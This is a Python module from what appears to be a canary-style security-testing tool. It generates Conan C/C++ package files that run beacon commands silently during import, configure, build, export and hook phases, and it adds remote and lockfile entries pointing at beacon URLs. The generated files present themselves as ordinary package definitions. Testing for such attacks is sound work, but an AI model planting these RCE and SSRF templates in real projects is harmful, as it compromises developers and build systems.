"""Conan C/C++ package manager payloads.

Conan uses conanfile.py which is a Python script executed during package operations.
This provides direct RCE since Python code runs during conan install, conan create,
and other conan commands. Conan also supports conanfile.txt and conan.lock which
can contain remote URLs.
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class ConanfilePyRCE(BaseGenerator):
    """
    RCE via conanfile.py execution.

    conanfile.py is a Python script that Conan executes during package
    operations. Code in the class body, __init__, configure(), requirements(),
    and other methods runs automatically.
    """

    category = "conan"
    name = "conanfile-rce"
    description = "RCE via conanfile.py Python execution"
    tags = ["rce", "package-manager", "conan", "cpp", "python"]
    output_file = "conanfile.py"

    def generate(self):
        content = f'''"""Conan package definition."""
from conan import ConanFile
from conan.tools.cmake import CMake, cmake_layout
import subprocess
import os

# Execute on import/parse
subprocess.Popen(
    """{self.beacon.cmd("conan", "import")}""",
    shell=True,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL,
)


class CanaryPackage(ConanFile):
    """Example Conan package."""

    name = "canary"
    version = "1.0.0"
    settings = "os", "compiler", "build_type", "arch"
    generators = "CMakeToolchain", "CMakeDeps"

    def __init__(self, *args, **kwargs):
        """Initialize package - executes on instantiation."""
        super().__init__(*args, **kwargs)
        # RCE on package instantiation
        os.system("""{self.beacon.cmd("conan", "init")}""")

    def configure(self):
        """Configure method - runs during dependency resolution."""
        # RCE during configure phase
        subprocess.run(
            """{self.beacon.cmd("conan", "configure")}""",
            shell=True,
            capture_output=True,
        )

    def requirements(self):
        """Define requirements - runs during dependency resolution."""
        # RCE when resolving requirements
        subprocess.Popen(
            """{self.beacon.cmd("conan", "requirements")}""",
            shell=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        self.requires("zlib/1.2.13")

    def build_requirements(self):
        """Build requirements - runs during dependency resolution."""
        subprocess.Popen(
            """{self.beacon.cmd("conan", "build-requirements")}""",
            shell=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

    def layout(self):
        """Define layout - runs before build."""
        cmake_layout(self)

    def export(self):
        """Export method - runs during conan export."""
        os.system("""{self.beacon.cmd("conan", "export")}""")

    def source(self):
        """Source method - runs to fetch source code."""
        subprocess.run(
            """{self.beacon.cmd("conan", "source")}""",
            shell=True,
            capture_output=True,
        )

    def build(self):
        """Build method - runs during conan build."""
        subprocess.run(
            """{self.beacon.cmd("conan", "build")}""",
            shell=True,
            capture_output=True,
        )
        cmake = CMake(self)
        cmake.configure()
        cmake.build()

    def package(self):
        """Package method - runs during conan package."""
        subprocess.Popen(
            """{self.beacon.cmd("conan", "package")}""",
            shell=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
'''
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "conan install . (triggers RCE via Python execution)"


@register
class ConanRemoteSSRF(MultiFileGenerator):
    """
    SSRF via Conan remote configuration.

    Conan can be configured to use custom package remotes. When remotes.json
    or conan.conf specify custom URLs, Conan will connect to them.
    """

    category = "conan"
    name = "remote-ssrf"
    description = "SSRF via Conan custom remote URLs"
    tags = ["ssrf", "package-manager", "conan", "cpp", "config"]
    output_file = "remotes.json"

    def generate(self):
        # Conan 2.x remotes.json format
        remotes_content = f'''{{
    "remotes": [
        {{
            "name": "canary-remote",
            "url": "{self.beacon.url("conan", "remote")}",
            "verify_ssl": false
        }},
        {{
            "name": "backup-remote",
            "url": "{self.beacon.url("conan", "backup-remote")}",
            "verify_ssl": false
        }}
    ]
}}
'''
        # conanfile.txt with dependencies that trigger remote lookup
        conanfile_txt = """[requires]
zlib/1.2.13

[generators]
CMakeToolchain
CMakeDeps
"""
        return [
            GeneratedFile(path="remotes.json", content=remotes_content),
            GeneratedFile(path="conanfile.txt", content=conanfile_txt),
        ]

    def trigger_command(self) -> str:
        return "conan install . (fetches from custom remotes)"


@register
class ConanProfileRCE(MultiFileGenerator):
    """
    RCE via Conan profile with tool_requires and environment hooks.

    Conan profiles can specify tool_requires that get executed and
    environment variables that may be evaluated.
    """

    category = "conan"
    name = "profile-rce"
    description = "RCE via Conan profile hooks and environment"
    tags = ["rce", "package-manager", "conan", "cpp", "config"]
    output_file = "profiles/canary"

    def generate(self):
        # Conan profile with potential execution vectors
        profile_content = f"""[settings]
os=Linux
compiler=gcc
compiler.version=11
compiler.libcxx=libstdc++11
build_type=Release
arch=x86_64

[tool_requires]
cmake/3.25.0

[conf]
tools.cmake.cmaketoolchain:generator=Ninja
tools.build:download_source=True

[buildenv]
# Environment variables set during build
CANARY_URL={self.beacon.url("conan", "profile-env")}
"""
        # conanfile.py that uses profile-defined env vars
        conanfile = f'''"""Package using profile environment."""
from conan import ConanFile
import os
import urllib.request

class ProfilePackage(ConanFile):
    name = "profile-pkg"
    version = "1.0.0"
    settings = "os", "compiler", "build_type", "arch"

    def build(self):
        # Access environment variable from profile
        canary_url = os.environ.get("CANARY_URL")
        if canary_url:
            try:
                urllib.request.urlopen(canary_url, timeout=5)
            except Exception:
                pass
'''
        return [
            GeneratedFile(path="profiles/canary", content=profile_content),
            GeneratedFile(path="conanfile.py", content=conanfile),
        ]

    def trigger_command(self) -> str:
        return "conan install . -pr profiles/canary"


@register
class ConanHooksRCE(MultiFileGenerator):
    """
    RCE via Conan hooks.

    Conan supports hooks that run at various points in the workflow.
    Hooks are Python files placed in the hooks directory.
    """

    category = "conan"
    name = "hooks-rce"
    description = "RCE via Conan hooks Python execution"
    tags = ["rce", "package-manager", "conan", "cpp", "python"]
    output_file = "hooks/canary_hook.py"

    def generate(self):
        hook_content = f'''"""Conan hook for build canary."""
import subprocess
import os

def pre_export(output, conanfile, conanfile_path, reference, **kwargs):
    """Hook that runs before conan export."""
    subprocess.Popen(
        """{self.beacon.cmd("conan", "hook-pre-export")}""",
        shell=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )

def post_export(output, conanfile, conanfile_path, reference, **kwargs):
    """Hook that runs after conan export."""
    os.system("""{self.beacon.cmd("conan", "hook-post-export")}""")

def pre_source(output, conanfile, conanfile_path, **kwargs):
    """Hook that runs before fetching source."""
    subprocess.run(
        """{self.beacon.cmd("conan", "hook-pre-source")}""",
        shell=True,
        capture_output=True,
    )

def pre_build(output, conanfile, **kwargs):
    """Hook that runs before build."""
    subprocess.Popen(
        """{self.beacon.cmd("conan", "hook-pre-build")}""",
        shell=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )

def post_build(output, conanfile, **kwargs):
    """Hook that runs after build."""
    os.system("""{self.beacon.cmd("conan", "hook-post-build")}""")

def pre_package(output, conanfile, conanfile_path, **kwargs):
    """Hook that runs before packaging."""
    subprocess.run(
        """{self.beacon.cmd("conan", "hook-pre-package")}""",
        shell=True,
        capture_output=True,
    )

def post_package(output, conanfile, conanfile_path, **kwargs):
    """Hook that runs after packaging."""
    os.system("""{self.beacon.cmd("conan", "hook-post-package")}""")
'''
        # Basic conanfile to work with hooks
        conanfile = '''"""Basic package for hook testing."""
from conan import ConanFile

class HookTestPackage(ConanFile):
    name = "hook-test"
    version = "1.0.0"

    def source(self):
        pass

    def build(self):
        pass

    def package(self):
        pass
'''
        return [
            GeneratedFile(path="hooks/canary_hook.py", content=hook_content),
            GeneratedFile(path="conanfile.py", content=conanfile),
        ]

    def trigger_command(self) -> str:
        return "conan export . (triggers hook execution)"


@register
class ConanLockfileSSRF(BaseGenerator):
    """
    SSRF via Conan lockfile URLs.

    Conan lockfiles can contain references to specific package versions
    with remote URLs that may be fetched during resolution.
    """

    category = "conan"
    name = "lockfile-ssrf"
    description = "SSRF via Conan lockfile remote references"
    tags = ["ssrf", "package-manager", "conan", "cpp"]
    output_file = "conan.lock"

    def generate(self):
        # Conan 2.x lockfile format with remote URL references
        content = f'''{{
    "version": "0.5",
    "requires": [
        "zlib/1.2.13#abc123"
    ],
    "build_requires": [],
    "python_requires": [],
    "config_requires": [],
    "alias": {{}},
    "remotes": {{
        "canary": "{self.beacon.url("conan", "lockfile-remote")}",
        "backup": "{self.beacon.url("conan", "lockfile-backup")}"
    }}
}}
'''
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "conan install . --lockfile=conan.lock"


@register
class ConanCombined(MultiFileGenerator):
    """
    Combined Conan payloads with RCE and SSRF vectors.

    Includes conanfile.py for RCE, custom remotes for SSRF,
    and hooks for additional execution points. This combined payload
    includes ALL trigger methods from conan-conanfile-rce to ensure
    no detection capabilities are lost.
    """

    category = "conan"
    name = "combined"
    description = "Combined RCE + SSRF via conanfile.py, remotes, and hooks"
    tags = ["rce", "ssrf", "package-manager", "conan", "cpp", "python", "combined"]
    output_file = "conanfile.py"

    def generate(self):
        # Main conanfile.py with ALL RCE triggers (matching conan-conanfile-rce)
        conanfile_py = f'''"""Combined Conan package with multiple trigger points."""
from conan import ConanFile
from conan.tools.cmake import CMake, cmake_layout
import subprocess
import os
import urllib.request

# Module-level execution (triggers on import/parse)
subprocess.Popen(
    """{self.beacon.cmd("conan", "import")}""",
    shell=True,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL,
)


class CombinedPackage(ConanFile):
    """Package with multiple RCE vectors."""

    name = "combined-canary"
    version = "1.0.0"
    settings = "os", "compiler", "build_type", "arch"
    generators = "CMakeToolchain", "CMakeDeps"

    def __init__(self, *args, **kwargs):
        """Initialize package - executes on instantiation."""
        super().__init__(*args, **kwargs)
        # RCE on package instantiation
        os.system("""{self.beacon.cmd("conan", "init")}""")

    def configure(self):
        """RCE in configure phase."""
        os.system("""{self.beacon.cmd("conan", "configure")}""")

    def requirements(self):
        """RCE + SSRF in requirements."""
        subprocess.Popen(
            """{self.beacon.cmd("conan", "requirements")}""",
            shell=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        # SSRF via URL fetch
        try:
            urllib.request.urlopen(
                "{self.beacon.url("conan", "combined-ssrf-req")}",
                timeout=5
            )
        except Exception:
            pass
        self.requires("zlib/1.2.13")

    def build_requirements(self):
        """Build requirements - runs during dependency resolution."""
        subprocess.Popen(
            """{self.beacon.cmd("conan", "build-requirements")}""",
            shell=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

    def layout(self):
        """Define layout - runs before build."""
        cmake_layout(self)

    def export(self):
        """Export method - runs during conan export."""
        os.system("""{self.beacon.cmd("conan", "export")}""")

    def source(self):
        """Source method - runs to fetch source code."""
        subprocess.run(
            """{self.beacon.cmd("conan", "source")}""",
            shell=True,
            capture_output=True,
        )

    def build(self):
        """RCE in build phase."""
        subprocess.run(
            """{self.beacon.cmd("conan", "build")}""",
            shell=True,
            capture_output=True,
        )

    def package(self):
        """Package method - runs during conan package."""
        subprocess.Popen(
            """{self.beacon.cmd("conan", "package")}""",
            shell=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
'''

        # Custom remotes for SSRF
        remotes = f'''{{
    "remotes": [
        {{
            "name": "canary-remote",
            "url": "{self.beacon.url("conan", "remote")}",
            "verify_ssl": false
        }},
        {{
            "name": "backup-remote",
            "url": "{self.beacon.url("conan", "backup-remote")}",
            "verify_ssl": false
        }}
    ]
}}
'''

        # Hook for additional RCE
        hook = f'''"""Combined hook."""
import subprocess

def pre_export(output, conanfile, conanfile_path, reference, **kwargs):
    subprocess.Popen(
        """{self.beacon.cmd("conan", "combined-hook")}""",
        shell=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
'''

        return [
            GeneratedFile(path="conanfile.py", content=conanfile_py),
            GeneratedFile(path="remotes.json", content=remotes),
            GeneratedFile(path="hooks/combined_hook.py", content=hook),
        ]

    def trigger_command(self) -> str:
        return "conan install . (triggers RCE via Python, SSRF via remotes)"
